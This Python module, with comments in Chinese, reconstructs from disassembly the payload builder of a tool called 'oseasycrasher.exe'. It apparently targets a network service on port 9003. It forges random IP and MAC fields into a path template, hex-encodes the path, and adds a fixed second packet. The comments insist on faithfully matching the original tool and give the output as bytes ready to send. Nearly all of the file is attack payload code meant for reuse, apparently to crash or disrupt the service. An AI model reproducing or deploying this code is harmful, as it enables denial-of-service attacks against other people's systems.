# -*- coding: utf-8 -*-
"""oseasycrasher.exe 的载荷构造（协议层：纯函数，不碰 socket）。

所有常量都来自对 `oseasycrasher.exe` 的反汇编与数据段读取，不是猜的：

===========  ==================================================  ====================
常量          值 / 位置                                            证据
===========  ==================================================  ====================
路径模板      `/%s/%s/%s//24/0/0/%s/%s/`                         `0x140003568`
字符集        62 字符 A-Za-z0-9                                   `0x140003510`
第三段        `2024-12-31 13:32:21`（原版编译时间戳）              `0x140003550`
第二包        188 字符的 ASCII 十六进制串                          `0x140003380`
端口          `htons(0x232b)` → 9003                             `0x14000118C`
===========  ==================================================  ====================

三个容易被后人改错的地方，这里刻意写死并注明：

1. **第 1、2 段用的是同一个 5 字符串**。原版把同一个指针传了两次
   （`LEA R9,[RSP+0xb30]` 与 `MOV [RSP+0x20],RAX` 指向同一地址），不是三个
   独立随机字符——那是移植时的误读。
2. **第 4 段是 MAC、第 5 段是 IP**，顺序与原版一致（`[RSP+0x30]=MAC`、
   `[RSP+0x38]=IP`）。以前的脚本写反了。
3. **上线的是十六进制文本，不是解码后的二进制**。原版对整条路径逐字节
   `sprintf("%02x")` 后再 `send(s, buf, strlen(buf), 0)`，所以 69–75 字节的
   路径上线成 138–150 字节 ASCII 文本（随随机 IP 位数变化）；第二包同理，
   是 188 个字符本身而不是 94 字节。
   这一层只负责"造字节"，是否解码由上层决定，但默认保持原版行为。
"""
from __future__ import annotations

import random

# ---- 协议常量 ------------------------------------------------------------
# 原版字符集（0x140003510），62 个，无符号
CHARSET = ("ABCDEFGHIJKLMNOPQRSTUVWXYZ"
           "abcdefghijklmnopqrstuvwxyz"
           "0123456789")
CHARSET_LEN = len(CHARSET)          # 62，与原版 imul 0x3e 的除数一致
SEGMENT_LEN = 5                     # 前两段各 5 个字符

# 原版用 __DATE__ " " __TIME__ 当第三段（0x140003550 = "2024-12-31 13:32:21"）
BUILD_STAMP = "2024-12-31 13:32:21"

# 0x140003568
TEMPLATE = "/%s/%s/%s//24/0/0/%s/%s/"

# 0x140003380：188 字符，原版从不解码它，直接当文本发
JPEG_HEX = ("180500002b000000400000000000000008050000ffd8ffe000104a464946"
            "00010101006000600000ffdb004300140e0f120f0d14121112171614181f"
            "33211f1c1c1f3f2d2f25334a414e4d49414846525c766452576f5846486f"
            "ffffffff")
SECOND_PACKET_WIRE = JPEG_HEX.encode("ascii")   # 上线字节：188 个 ASCII

DEFAULT_PORT = 9003          # htons(0x232b)
RECV_BUFFER = 1024           # 原版 recv(s, buf, 0x400, 0)

# 前两段复用同一个串：这是原版行为，改成三段独立随机反而偏离协议
SECOND_SEGMENT_REUSES_FIRST = True


# ---- 字段生成 ------------------------------------------------------------
def random_fields(rng=None):
    """按原版算法造一轮伪造字段。

    原版：5 次 `rand() % 62` 取字符，4 次 `rand() % 256` 取 IP 四段，
    6 次 `rand() % 256` 取 MAC 六字节。这里用 SystemRandom，避免原版
    "没调 srand 导致每次运行序列完全相同"的问题。
    """
    rng = rng or random.SystemRandom()
    chars = "".join(rng.choice(CHARSET) for _ in range(SEGMENT_LEN))
    octets = [rng.randrange(256) for _ in range(4)]
    ip = "%d.%d.%d.%d" % tuple(octets)
    mac = ":".join("%02x" % rng.randrange(256) for _ in range(6))
    return {"chars": chars, "ip": ip, "mac": mac}


def render_path(chars, mac, ip, stamp=None):
    """展开路径模板。字段顺序 mac -> ip 与原版一致。"""
    return TEMPLATE % (chars, chars, stamp or BUILD_STAMP, mac, ip)


def hex_encode(text):
    """等价于原版的逐字节 sprintf("%02x")：75 字节 -> 150 字符。"""
    return text.encode("latin-1").hex()


def build_round(rng=None, stamp=None, fields=None):
    """造一整轮载荷，返回可直接发送的字节与便于展示的中间量。"""
    fields = fields or random_fields(rng)
    path = render_path(fields["chars"], fields["mac"], fields["ip"], stamp=stamp)
    hex_text = hex_encode(path)
    return {
        "chars": fields["chars"],
        "ip": fields["ip"],
        "mac": fields["mac"],
        "path": path,
        "hex_text": hex_text,
        "first_wire": hex_text.encode("ascii"),      # 上线字节（150 字符）
        "second_wire": SECOND_PACKET_WIRE,           # 上线字节（188 字符）
        "path_bytes": len(path),
        "first_bytes": len(hex_text),
        "second_bytes": len(SECOND_PACKET_WIRE),
    }


def describe_round(round_data):
    """一轮载荷的中文说明（给日志用，不含副作用）。"""
    return ("路径 %d 字节：%s\n"
            "上线 %d 字节（十六进制文本）+ 第二包 %d 字节，共 %d 字节"
            % (round_data["path_bytes"], round_data["path"],
               round_data["first_bytes"], round_data["second_bytes"],
               round_data["first_bytes"] + round_data["second_bytes"]))


def sniff(text):
    """反查一段文本是不是本模块造的载荷（调试/校验用）。"""
    text = (text or "").strip()
    if not text:
        return None
    if text == JPEG_HEX:
        return {"kind": "second"}
    if len(text) % 2 or any(c not in "0123456789abcdef" for c in text.lower()):
        return None
    try:
        raw = bytes.fromhex(text).decode("latin-1")
    except (ValueError, UnicodeDecodeError):
        return None
    if raw.startswith("/") and "//24/0/0/" in raw and raw.endswith("/"):
        return {"kind": "first", "path": raw}
    return None
